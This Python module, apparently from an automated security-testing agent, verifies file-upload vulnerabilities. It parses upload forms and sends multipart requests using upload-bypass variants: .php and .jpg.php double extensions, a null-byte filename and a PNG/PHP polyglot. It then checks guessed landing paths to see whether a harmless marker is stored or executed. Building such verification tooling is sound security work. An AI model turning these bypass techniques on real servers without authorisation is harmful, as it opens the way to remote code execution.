"""文件上传验证（CP-5 · 5.1，CP-5 补强：二进制/表单字段/落地候选）。

验证链路：
    (可选) GET 上传页取 CSRF → multipart 上传（文本/二进制/多态）
      → 若给出或可推导 landing 模板，再 GET 落地文件
      → 判定"被接受 / 落地可见 / 落地可执行"

安全边界：
- 默认 `mode="stored"`：只上传含随机标记的文件，落到哪算哪，不执行；
- `mode="exec"` 才写成 `<?php echo "<marker>"; ?>`，用于证明"落地后被执行"；
- 不投递 .htaccess、不写系统目录、不做路径穿越落盘。
"""
from __future__ import annotations

import base64
import re
import uuid
from typing import Any, Optional
from urllib.parse import quote, urljoin, urlsplit

DANGEROUS_EXTS = (
    ".php", ".phtml", ".php3", ".php4", ".php5", ".pht", ".phar",
    ".jsp", ".jspx", ".asp", ".aspx", ".ashx", ".asmx", ".cgi", ".pl",
)

PNG_MAGIC = b"\x89PNG\r\n\x1a\n"

UPLOAD_ERROR_MARKERS = (
    "not allowed", "invalid file", "file type", "unsupported", "forbidden",
    "permission denied", "too large", "exceeded", "上传失败", "不允许", "文件类型",
    "非法文件", "禁止上传",
)

_BLOCKED_STATUS = (401, 403, 400, 413, 415, 422)

_FORM_RE = re.compile(r"<form\b[^>]*>.*?</form>", re.I | re.S)
_INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
_FILE_INPUT_RE = re.compile(r"<input\b[^>]*type\s*=\s*[\"']?file[\"']?[^>]*>", re.I)
_INPUT_NAME_RE = re.compile(r"name\s*=\s*[\"']([^\"']+)[\"']", re.I)
_INPUT_VALUE_RE = re.compile(r"value\s*=\s*[\"']([^\"']*)[\"']", re.I)
_INPUT_TYPE_RE = re.compile(r"type\s*=\s*[\"']?([A-Za-z]+)", re.I)
_ACTION_RE = re.compile(r"action\s*=\s*[\"']([^\"']*)[\"']", re.I)
_ENCTYPE_RE = re.compile(r"enctype\s*=\s*[\"']([^\"']+)[\"']", re.I)
_TOKEN_HINTS = ("csrf", "xsrf", "token", "authenticity", "nonce")


def find_upload_forms(html: str) -> list[dict[str, Any]]:
    """从 HTML 里提取 multipart 上传表单（action / 文件字段 / 隐藏字段值）。"""
    if not isinstance(html, str):
        return []
    out: list[dict[str, Any]] = []
    for block in _FORM_RE.findall(html):
        enc = _ENCTYPE_RE.search(block)
        if not enc or "multipart/form-data" not in enc.group(1).lower():
            continue
        file_inputs = _FILE_INPUT_RE.findall(block)
        if not file_inputs:
            continue
        field = None
        for inp in file_inputs:
            m = _INPUT_NAME_RE.search(inp)
            if m:
                field = m.group(1)
                break
        action = _ACTION_RE.search(block)
        fields: dict[str, str] = {}
        for tag in _INPUT_RE.findall(block):
            name_m = _INPUT_NAME_RE.search(tag)
            if not name_m:
                continue
            type_m = _INPUT_TYPE_RE.search(tag)
            if type_m and type_m.group(1).lower() == "file":
                continue
            value_m = _INPUT_VALUE_RE.search(tag)
            fields[name_m.group(1)] = value_m.group(1) if value_m else ""
        out.append({
            "action": action.group(1) if action else "",
            "file_field": field or "file",
            "fields": fields,
        })
    return out


def guess_file_field(html: str) -> Optional[str]:
    forms = find_upload_forms(html)
    return forms[0]["file_field"] if forms else None


def _resolve_action(signal: str, action: str) -> Optional[str]:
    if not action:
        return None
    if action.startswith("http://") or action.startswith("https://"):
        return action
    base = _first_url(signal) or ""
    if not base:
        return None
    return urljoin(base, action)


def _first_url(text: Any) -> Optional[str]:
    if not isinstance(text, str):
        return None
    m = re.search(r"https?://[^\s\"'<>]+", text)
    return m.group(0) if m else None


def build_multipart(
    fields: dict[str, str],
    *,
    file_field: str,
    filename: str,
    content: str,
    content_type: str = "application/octet-stream",
    boundary: Optional[str] = None,
) -> tuple[str, str]:
    """文本版 multipart（兼容旧调用）。"""
    boundary = boundary or f"----SentinelX{uuid.uuid4().hex}"
    lines: list[str] = []
    for name, value in (fields or {}).items():
        lines += [
            f"--{boundary}",
            f'Content-Disposition: form-data; name="{name}"',
            "",
            str(value),
        ]
    lines += [
        f"--{boundary}",
        f'Content-Disposition: form-data; name="{file_field}"; filename="{filename}"',
        f"Content-Type: {content_type}",
        "",
        content,
        f"--{boundary}--",
        "",
    ]
    return "\r\n".join(lines), f"multipart/form-data; boundary={boundary}"


def build_multipart_bytes(
    fields: dict[str, str],
    *,
    file_field: str,
    filename: str,
    content: bytes,
    content_type: str = "application/octet-stream",
    boundary: Optional[str] = None,
) -> tuple[bytes, str]:
    """二进制版 multipart：文件段按字节拼，字段仍是 UTF-8。"""
    boundary = boundary or f"----SentinelX{uuid.uuid4().hex}"
    chunks: list[bytes] = []
    for name, value in (fields or {}).items():
        chunks.append(
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
            f"{value}\r\n".encode("utf-8")
        )
    chunks.append(
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{file_field}"; filename="{filename}"\r\n'
        f"Content-Type: {content_type}\r\n\r\n".encode("utf-8")
    )
    chunks.append(content)
    chunks.append(f"\r\n--{boundary}--\r\n".encode("utf-8"))
    return b"".join(chunks), f"multipart/form-data; boundary={boundary}"


def filename_variants(marker: str) -> list[dict[str, str]]:
    """常见文本上传绕过组合（顺序即优先级）。"""
    stem = f"sntl_{marker[:8]}"
    return [
        {"name": f"{stem}.php", "mime": "application/x-php", "prefix": "",
         "id": "ext-php", "hypothesis": "直接上传 .php 扩展名被接受并可访问",
         "note": "最直接的扩展名校验缺失"},
        {"name": f"{stem}.jpg.php", "mime": "image/jpeg", "prefix": "GIF89a\n",
         "id": "double-ext", "hypothesis": "双扩展名 .jpg.php 绕过扩展名黑名单",
         "note": "部分中间件只看最后一个点之前的扩展名"},
        {"name": f"{stem}.php%00.jpg", "mime": "image/jpeg", "prefix": "GIF89a\n",
         "id": "null-byte", "hypothesis": "文件名空字节截断绕过扩展名校验",
         "note": "PHP < 5.3.4 等旧运行时可能截断；仅作可行性判定"},
    ]


def binary_variants(marker: str, *, exec_mode: bool = False,
                    limit: int = 2) -> list[dict[str, Any]]:
    """二进制/多态上传：PNG 头 + 标记（可选 PHP echo）。"""
    stem = f"sntl_{marker[:8]}"
    body = PNG_MAGIC + b"\x00\x00\x00\rIHDR" + marker.encode("utf-8")
    poly = PNG_MAGIC + b"\x00\x00\x00\rIHDR" + (
        f'<?php echo "{marker}"; ?>'.encode("utf-8") if exec_mode
        else marker.encode("utf-8")
    )
    items = [
        {"name": f"{stem}.png", "mime": "image/png", "content": body,
         "id": "binary-png", "hypothesis": "图片上传未校验内容，可携带任意字节",
         "note": "PNG 魔术字节 + 随机标记"},
        {"name": f"{stem}.png.php", "mime": "image/png", "content": poly,
         "id": "binary-polyglot", "hypothesis": "图片多态文件（PNG 头 + 可执行表达式）可上传",
         "note": "PNG 头 + PHP 表达式；执行需 mode=exec"},
    ]
    return items[: max(1, limit)]


def landing_candidates(upload_url: str) -> list[str]:
    """从上传接口推导可能的落地路径（只用于验证，不写死到目标）。"""
    try:
        parts = urlsplit(upload_url)
    except ValueError:
        return []
    base = f"{parts.scheme}://{parts.netloc}"
    directory = parts.path.rsplit("/", 1)[0] or ""
    raw = [
        f"{base}{directory}/uploads/{{filename}}",
        f"{base}{directory}/files/{{filename}}",
        f"{base}/uploads/{{filename}}",
        f"{base}/files/{{filename}}",
    ]
    out: list[str] = []
    for item in raw:
        if item not in out and item != upload_url:
            out.append(item)
    return out


def _status(resp: Any) -> int:
    try:
        return int((resp or {}).get("status") or 0)
    except (TypeError, ValueError):
        return 0


def _body(resp: Any) -> str:
    if not isinstance(resp, dict):
        return ""
    return str(resp.get("body") or resp.get("body_preview") or "")


def _location(resp: Any) -> str:
    if not isinstance(resp, dict):
        return ""
    headers = resp.get("headers") or {}
    if isinstance(headers, dict):
        for k, v in headers.items():
            if str(k).lower() == "location":
                return str(v)
    return ""


def _label(resp: Any) -> str:
    return str((resp or {}).get("label") or "") if isinstance(resp, dict) else ""


def looks_blocked(resp: Any) -> bool:
    st = _status(resp)
    if st in (401, 403):
        return True
    body = _body(resp).lower()
    return any(m in body for m in UPLOAD_ERROR_MARKERS)


def _find_upload(results: list[Any]) -> Any:
    for resp in results:
        if _label(resp).startswith("upload:send"):
            return resp
    return results[0] if results else {}


def _landings(results: list[Any]) -> list[Any]:
    return [r for r in results if _label(r).startswith("upload:landing")]


def judge_accepted(results: Any) -> tuple[str, float, str]:
    """只判断"上传请求被服务端接受"（未验证落地）。"""
    resp = results if isinstance(results, dict) else _find_upload(results)
    if not isinstance(resp, dict):
        return "uncertain", 0.2, "上传无响应"
    if resp.get("error"):
        return "uncertain", 0.2, f"上传执行失败: {str(resp.get('error'))[:120]}"
    st = _status(resp)
    if looks_blocked(resp):
        return "fail", 0.8, f"上传被拒（{st}）或响应含拒绝特征"
    if st in (200, 201, 202, 204):
        return "success", 0.6, f"上传被接受（{st}），但未验证落地路径"
    if st in (301, 302, 303, 307, 308):
        loc = _location(resp).lower()
        if any(k in loc for k in ("login", "signin")):
            return "fail", 0.7, "上传被重定向到登录页"
        return "uncertain", 0.4, f"上传重定向到 {loc[:80]}，需追落地"
    if st in _BLOCKED_STATUS:
        return "fail", 0.7, f"上传被校验拒绝（{st}）"
    if st >= 500:
        return "uncertain", 0.3, f"服务端错误 {st}"
    return "uncertain", 0.35, f"状态 {st} 无法判定"


def judge_stored(results: Any, marker: str) -> tuple[str, float, str]:
    """上传 + 访问落地文件（可多个候选路径），判定"文件真的落地且可访问"。"""
    if isinstance(results, dict):
        return judge_accepted(results)
    upload = _find_upload(results)
    accepted, conf, note = judge_accepted(upload)
    if accepted == "fail":
        return "fail", conf, note
    landings = _landings(results)
    if not landings:
        return "uncertain", 0.4, "没有落地路径可验证"
    for landing in landings:
        if not isinstance(landing, dict) or landing.get("error"):
            continue
        st, body = _status(landing), _body(landing)
        if st == 200 and marker and marker in body:
            return "success", 0.92, (
                f"落地文件可访问且含上传标记 {marker}（{_label(landing) or 'landing'}）"
            )
    statuses = [_status(x) for x in landings]
    if all(st == 404 for st in statuses):
        return "uncertain", 0.55, "所有落地候选均 404（上传被接受但落盘路径不可预测）"
    if any(st == 200 for st in statuses):
        return "uncertain", 0.5, "落地路径 200 但未回显标记（可能被重命名/转码）"
    if any(st in (401, 403) for st in statuses):
        return "uncertain", 0.5, "落地文件被访问控制拦截"
    return "uncertain", 0.4, f"落地访问状态 {statuses}，无法判定"


def judge_exec(results: Any, marker: str) -> tuple[str, float, str]:
    """判定"落地文件被执行"（exec 模式专用），看最后一个落地响应。"""
    if isinstance(results, dict):
        landing = results
    else:
        landings = _landings(results)
        landing = landings[-1] if landings else _find_upload(results)
    if not isinstance(landing, dict):
        return "uncertain", 0.2, "无落地响应"
    if landing.get("error"):
        return "uncertain", 0.2, f"落地访问失败: {str(landing.get('error'))[:120]}"
    st, body = _status(landing), _body(landing)
    if st != 200:
        return "uncertain", 0.3, f"落地访问状态 {st}"
    if marker and marker in body and "<?php" not in body.lower():
        return "success", 0.9, "落地文件被执行：标记被求值且未回显源码"
    if "<?php" in body.lower() or "<?=" in body.lower():
        return "fail", 0.7, "落地文件以源码形式返回（未执行）"
    return "uncertain", 0.4, "落地响应未包含执行标记"


def _with_landing(template: str, filename: str) -> str:
    if "{filename}" in template:
        return template.replace("{filename}", quote(filename))
    base = template.rstrip("/")
    return f"{base}/{quote(filename)}"


def plan(
    signal: str,
    *,
    upload_url: Optional[str] = None,
    file_field: Optional[str] = None,
    marker: Optional[str] = None,
    landing_template: Optional[str] = None,
    mode: str = "stored",
    fields: Optional[dict[str, str]] = None,
    max_branches: int = 3,
) -> dict[str, Any]:
    """规划上传验证分支。返回 {"ok","family":"upload","branches":[...]}。"""
    from app.agents.branches import new_branch

    forms = find_upload_forms(signal)
    form = forms[0] if forms else {}
    url = upload_url or _resolve_action(signal, form.get("action") or "") or _first_url(signal)
    if not url:
        return {"ok": False, "family": "upload", "reason": "缺少上传接口 URL"}

    field = file_field or form.get("file_field") or "file"
    marker = marker or f"SNTL_UPLOAD_{uuid.uuid4().hex[:10].upper()}"
    mode = "exec" if str(mode).lower() == "exec" else "stored"
    base_fields = dict(fields if fields is not None else (form.get("fields") or {}))

    # 隐藏 token 为空时，先 GET 上传页并运行时提取（{{s1.html:NAME}}）
    token_fields = [n for n in base_fields if any(h in n.lower() for h in _TOKEN_HINTS)]
    missing_tokens = [n for n in token_fields if not base_fields.get(n)]
    setup_steps: list[dict[str, Any]] = []
    if missing_tokens and form.get("action"):
        setup_steps.append({
            "tool": "http_request",
            "args": {"method": "GET", "url": url, "label": "upload:form"},
        })
        for n in missing_tokens:
            base_fields[n] = f"{{{{s1.html:{n}}}}}"

    landings = ([landing_template] if landing_template
                else landing_candidates(url))
    landings = landings[:2]

    variants: list[dict[str, Any]] = []
    for item in filename_variants(marker):
        variants.append({**item, "binary": False})
    for item in binary_variants(marker, exec_mode=(mode == "exec")):
        variants.append({**item, "binary": True})
    variants = variants[: max(1, max_branches)]

    branches = []
    for variant in variants:
        if variant["binary"]:
            body_bytes, content_type = build_multipart_bytes(
                base_fields, file_field=field, filename=variant["name"],
                content=variant["content"], content_type=variant["mime"],
            )
            upload_args = {
                "method": "POST", "url": url,
                "headers": {"Content-Type": content_type},
                "bodyBase64": base64.b64encode(body_bytes).decode("ascii"),
                "label": f"upload:send:{variant['id']}",
            }
        else:
            payload = (f"{variant['prefix']}<?php echo \"{marker}\"; ?>"
                       if mode == "exec" else f"{variant['prefix']}{marker}\n")
            body, content_type = build_multipart(
                base_fields, file_field=field, filename=variant["name"],
                content=payload, content_type=variant["mime"],
            )
            upload_args = {
                "method": "POST", "url": url,
                "headers": {"Content-Type": content_type},
                "body": body, "bodyEncoding": "raw",
                "label": f"upload:send:{variant['id']}",
            }
        steps = [*setup_steps, {"tool": "http_request", "args": upload_args}]
        for idx, template in enumerate(landings):
            steps.append({
                "tool": "http_request",
                "args": {
                    "method": "GET",
                    "url": _with_landing(template, variant["name"]),
                    "label": f"upload:landing:{variant['id']}:{idx}",
                },
            })
        judge: dict[str, Any] = {"kind": "upload_accepted"}
        if landings:
            judge = ({"kind": "upload_exec", "marker": marker} if mode == "exec"
                     else {"kind": "upload_stored", "marker": marker})
        branches.append(new_branch(
            "other",
            variant["hypothesis"],
            tool="http_request",
            args=upload_args,
            steps=steps,
            judge=judge,
            mechanism_pattern_id="file-upload",
            notes=variant["note"],
        ))
    return {"ok": True, "family": "upload", "upload_url": url, "field": field,
            "marker": marker, "mode": mode, "fields": base_fields,
            "landings": landings, "branches": branches}
